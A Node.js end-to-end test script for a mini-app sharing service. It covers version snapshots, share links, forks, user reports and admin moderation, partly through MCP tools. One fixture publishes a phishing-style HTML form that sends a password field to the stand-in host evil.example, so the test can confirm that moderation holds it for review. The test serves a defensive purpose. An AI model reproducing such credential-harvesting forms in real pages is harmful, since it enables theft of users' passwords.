// 版本快照、链接分享、收藏、举报、审核的端到端测试（临时数据目录，短信测试模式）。
// 用法：node scripts/test-share.js
import { spawn } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { createTestDb } from './test-db.js';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { StreamableHTTPClientTransport } from '@modelcontextprotocol/sdk/client/streamableHttp.js';

const PORT = 3798;
const BASE = `http://127.0.0.1:${PORT}`;
let failed = 0;
const check = (name, cond, extra = '') => { console.log(`${cond ? '✓' : '✗'} ${name}${extra ? `  (${extra})` : ''}`); if (!cond) failed += 1; };

const codes = {};
const testDb = await createTestDb();
function startServer(dataDir, env = {}) {
  const proc = spawn(process.execPath, ['server.js'], { env: { ...process.env, PORT, POCKETBOX_DATA: dataDir, PB_DB_URL: testDb.url, ...env }, stdio: ['ignore', 'pipe', 'pipe'] });
  return new Promise((resolve) => {
    proc.stdout.on('data', (buf) => {
      const text = buf.toString();
      for (const m of text.matchAll(/(\d{11}) 的验证码：(\d{6})/g)) codes[m[1]] = m[2];
      if (text.includes('已启动')) resolve(proc);
    });
    proc.stderr.on('data', (b) => process.stderr.write(b));
  });
}
const stop = (proc) => new Promise((r) => { proc.on('exit', r); proc.kill(); });

async function api(p, { method = 'GET', body, session, headers = {} } = {}) {
  const h = { 'content-type': 'application/json', ...headers };
  if (session) h['x-pb-session'] = session;
  const res = await fetch(BASE + p, { method, headers: h, body: body === undefined ? undefined : JSON.stringify(body) });
  const text = await res.text();
  let data;
  try { data = JSON.parse(text); } catch { data = text; }
  return { status: res.status, data };
}

async function login(phone) {
  delete codes[phone];
  await api('/api/auth/code', { method: 'POST', body: { phone } });
  for (let i = 0; i < 50 && !codes[phone]; i++) await new Promise((r) => setTimeout(r, 20)); // 验证码从服务的输出里读，可能比响应晚到一点
  const r = await api('/api/auth/login', { method: 'POST', body: { phone, code: codes[phone], agreed: true } });
  const me = await api('/api/me', { session: r.data.token });
  return { session: r.data.token, key: me.data.mcpKey, me: me.data };
}

async function mcp(key) {
  const client = new Client({ name: 'test', version: '0' });
  await client.connect(new StreamableHTTPClientTransport(new URL(`${BASE}/mcp`), { requestInit: { headers: { 'x-pb-key': key } } }));
  return {
    call: async (name, args = {}) => {
      const r = await client.callTool({ name, arguments: args });
      return { error: !!r.isError, text: r.content.map((c) => c.text).join('\n') };
    },
    close: () => client.close(),
  };
}

const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'pb-share-'));
const dataDir = path.join(tmp, 'data');
fs.mkdirSync(dataDir, { recursive: true });
fs.writeFileSync(path.join(dataDir, 'moderation-words.txt'), '# 测试词表\nblock:违禁测试词\n待审测试词\n');
const ADMIN = '13800000011', U1 = '13900000012', U2 = '13700000013', U3 = '13600000014', U4 = '13500000015';
const server = await startServer(dataDir, { PB_ADMIN_PHONES: ADMIN });

try {
  const admin = await login(ADMIN);
  const u1 = await login(U1);
  check('管理员能看到分享入口', admin.me.features?.share === true);
  check('普通用户内测期间看不到分享入口', u1.me.features?.share === false);

  // ---- 版本快照 ----
  const m = await mcp(admin.key);
  await m.call('publish_app', { id: 'counter', name: '计数器', icon: '🔢', html: '<h1>v1</h1>' });
  await m.call('publish_app', { id: 'counter', name: '计数器', html: '<h1>v2</h1>' });
  await m.call('publish_app', { id: 'counter', name: '计数器', html: '<h1>v3</h1>' });
  const vers = await api('/api/apps/counter/versions', { session: admin.session });
  check('保存了 3 个历史版本', vers.data.length === 3 && vers.data[0].version === 3, JSON.stringify(vers.data.map((v) => v.version)));
  const lv = await m.call('list_versions', { id: 'counter' });
  check('MCP list_versions 可用', !lv.error && lv.text.includes('v1'));
  const rs = await m.call('restore_version', { id: 'counter', version: 1 });
  check('MCP restore_version 回滚为新版本', !rs.error && rs.text.includes('第 4 版'), rs.text);
  const cur = await api('/api/apps/counter', { session: admin.session });
  check('回滚后内容是 v1', cur.data.html === '<h1>v1</h1>' && cur.data.meta.version === 4);
  const r2 = await api('/api/apps/counter/restore', { method: 'POST', session: admin.session, body: { version: 3 } });
  check('App 接口回滚', r2.status === 200 && r2.data.version === 5);
  check('不存在的版本回滚报错', (await api('/api/apps/counter/restore', { method: 'POST', session: admin.session, body: { version: 99 } })).status === 400);

  // ---- 分享 ----
  check('普通用户不能分享（内测）', (await api('/api/apps/water/share', { method: 'POST', session: u1.session, body: {} })).status === 403);
  const sh = await api('/api/apps/counter/share', { method: 'POST', session: admin.session, body: {} });
  check('管理员分享成功并自动上线', sh.status === 200 && sh.data.share.status === 'approved', JSON.stringify(sh.data));
  const sid = sh.data.share.id;
  check('分享链接格式正确', /\/s\/[a-z0-9]{10}$/.test(sh.data.share.url));

  const page = await api(`/s/${sid}`);
  check('分享页可直接打开，标题含小应用名', page.status === 200 && page.data.includes('<title>🔢 计数器</title>'));
  check('分享页标注 AI 生成', page.data.includes('AI 生成'));
  const pub = await api(`/api/share/${sid}`);
  check('匿名可获取分享内容', pub.status === 200 && pub.data.html === '<h1>v3</h1>' && pub.data.aiGenerated === true);
  check('公开信息不含作者账号', !JSON.stringify(pub.data).includes(ADMIN) && !('ownerUid' in pub.data));
  await api(`/api/share/${sid}`);
  check('同一人当天重复打开只计一次', (await api(`/api/share/${sid}`)).data.stats.views === 1);

  // 作者改了小应用，分享出去的仍是快照
  await m.call('publish_app', { id: 'counter', name: '计数器', html: '<h1>v6 草稿</h1>' });
  check('作者修改后分享内容不变（快照）', (await api(`/api/share/${sid}`)).data.html === '<h1>v3</h1>');
  const st = await api('/api/apps/counter/share', { session: admin.session });
  check('作者能看到分享已过期提示', st.data.share.outdated === true);
  const upd = await api('/api/apps/counter/share', { method: 'POST', session: admin.session, body: {} });
  check('更新分享沿用同一链接', upd.data.share.id === sid && (await api(`/api/share/${sid}`)).data.html === '<h1>v6 草稿</h1>');

  // ---- 收藏 = 复制 ----
  check('未登录不能收藏', (await api(`/api/share/${sid}/fork`, { method: 'POST', body: {} })).status === 401);
  const fk = await api(`/api/share/${sid}/fork`, { method: 'POST', session: u1.session, body: {} });
  check('用户收藏成功', fk.status === 200 && fk.data.already === false);
  const mine = await api(`/api/apps/${fk.data.appId}`, { session: u1.session });
  check('收藏后是自己的一份（记录来源）', mine.data.meta.forkedFrom === sid && mine.data.meta.authorUid !== undefined && mine.data.html === '<h1>v6 草稿</h1>');
  const fk2 = await api(`/api/share/${sid}/fork`, { method: 'POST', session: u1.session, body: {} });
  check('重复收藏不再复制', fk2.data.already === true && fk2.data.appId === fk.data.appId);
  check('收藏数只加一次', (await api(`/api/share/${sid}`)).data.stats.favorites === 1);
  check('分享接口告诉已收藏的用户', (await api(`/api/share/${sid}`, { session: u1.session })).data.favorited === fk.data.appId);
  check('作者不能收藏自己的', (await api(`/api/share/${sid}/fork`, { method: 'POST', session: admin.session, body: {} })).status === 400);
  // 收藏者的数据和作者隔离
  await api(`/api/kv/${fk.data.appId}`, { method: 'POST', session: u1.session, body: { key: 'n', value: 42 } });
  check('作者看不到收藏者的数据', !('n' in (await api('/api/kv/counter', { session: admin.session })).data));

  // ---- 审核 ----
  await m.call('publish_app', { id: 'bad', name: '坏应用', html: '<p>这里有违禁测试词</p>' });
  const bad = await api('/api/apps/bad/share', { method: 'POST', session: admin.session, body: {} });
  check('命中禁用词直接拒绝分享', bad.status === 422 && bad.data.error.includes('违禁测试词'), JSON.stringify(bad.data));
  await m.call('publish_app', { id: 'phish', name: '登录', html: '<form action="https://evil.example/x"><input type="password"></form>' });
  const ph = await api('/api/apps/phish/share', { method: 'POST', session: admin.session, body: {} });
  check('可疑代码转人工审核', ph.status === 200 && ph.data.share.status === 'pending' && ph.data.share.review.reasons.length >= 2, JSON.stringify(ph.data.share?.review));
  check('待审核的分享别人打不开', (await api(`/api/share/${ph.data.share.id}`)).status === 404);
  await m.call('publish_app', { id: 'word', name: '待审', html: '<p>待审测试词</p>' });
  check('命中敏感词转人工', (await api('/api/apps/word/share', { method: 'POST', session: admin.session, body: {} })).data.share.status === 'pending');

  const queue = await api('/api/admin/shares?status=pending', { session: admin.session });
  check('管理后台能看到待审核队列', queue.status === 200 && queue.data.length === 2);
  check('后台列表不泄露收藏者名单', !('favoritedBy' in queue.data[0]));
  check('普通用户不能访问审核接口', (await api('/api/admin/shares', { session: u1.session })).status === 403);
  check('驳回必须写原因', (await api(`/api/admin/shares/${ph.data.share.id}`, { method: 'POST', session: admin.session, body: { action: 'reject' } })).status === 400);
  const ap = await api(`/api/admin/shares/${ph.data.share.id}`, { method: 'POST', session: admin.session, body: { action: 'approve' } });
  check('管理员通过后可以打开', ap.data.status === 'approved' && (await api(`/api/share/${ph.data.share.id}`)).status === 200);

  // ---- 举报：3 个不同的人举报后自动下线 ----
  check('举报原因必填', (await api(`/api/share/${sid}/report`, { method: 'POST', body: { reason: '随便' } })).status === 400);
  const reporters = [u1, await login(U2), await login(U3)];
  for (const r of reporters) await api(`/api/share/${sid}/report`, { method: 'POST', session: r.session, body: { reason: '诈骗 / 钓鱼', detail: '测试' } });
  const after = await api(`/api/share/${sid}`);
  check('3 人举报后自动下线待复核', after.status === 404 && after.data.status === 'pending', JSON.stringify(after.data));
  const ov = await api('/api/admin/overview', { session: admin.session });
  check('概览显示未处理举报数', ov.data.reportsOpen === 3, JSON.stringify(ov.data));
  const ban = await api(`/api/admin/shares/${sid}`, { method: 'POST', session: admin.session, body: { action: 'ban', reason: '测试下架' } });
  check('永久下架', ban.data.status === 'banned' && (await api(`/api/admin/overview`, { session: admin.session })).data.reportsOpen === 0);
  check('下架后作者看到原因', (await api('/api/apps/counter/share', { session: admin.session })).data.share?.review?.note === '测试下架');
  const reshare = await api('/api/apps/counter/share', { method: 'POST', session: admin.session, body: {} });
  check('被下架后重新分享换新链接', reshare.status === 200 && reshare.data.share.id !== sid);
  check('下架过的重新分享要管理员通过，不能自动上线', reshare.data.share.status === 'pending' && (await api(`/api/share/${reshare.data.share.id}`)).status === 404);
  await api('/api/apps/counter/share', { method: 'DELETE', session: admin.session });
  check('先撤回再分享也绕不过', (await api('/api/apps/counter/share', { method: 'POST', session: admin.session, body: {} })).data.share.status === 'pending');
  await api(`/api/admin/shares/${reshare.data.share.id}`, { method: 'POST', session: admin.session, body: { action: 'approve' } });
  check('管理员通过后恢复正常，再更新自动上线', (await api('/api/apps/counter/share', { method: 'POST', session: admin.session, body: {} })).data.share.status === 'approved');
  check('收藏者的副本不受作者下架影响', (await api(`/api/apps/${fk.data.appId}`, { session: u1.session })).status === 200);

  // ---- 撤回 / 删除 ----
  const nid = reshare.data.share.id;
  await api('/api/apps/counter/share', { method: 'DELETE', session: admin.session });
  check('作者撤回后链接失效', (await api(`/api/share/${nid}`)).status === 404);
  await api('/api/apps/counter/share', { method: 'POST', session: admin.session, body: {} });
  check('撤回后再分享沿用同一链接', (await api('/api/apps/counter/share', { session: admin.session })).data.share.id === nid);
  await api('/api/apps/counter', { method: 'DELETE', session: admin.session });
  check('删除小应用后分享失效', (await api(`/api/share/${nid}`)).status === 404);

  // ---- 网页版收藏的 App 外壳不受影响 ----
  check('无效分享 id 返回 404', (await api('/s/ABC')).status === 404 && (await api('/api/share/zzzzzzzzzz')).status === 404);
  const u4 = await login(U4);
  check('新用户仍有示例小应用，版本接口可用', (await api('/api/apps/water/versions', { session: u4.session })).data.length >= 1);
  await m.close();
} finally {
  await stop(server);
  fs.rmSync(tmp, { recursive: true, force: true });
  await testDb.drop();
}

console.log(failed ? `\n${failed} 项失败` : '\n全部通过');
await new Promise((r) => setTimeout(r, 300)); // Windows 上刚发完请求就退出，Node 偶尔会崩溃
process.exit(failed ? 1 : 0);
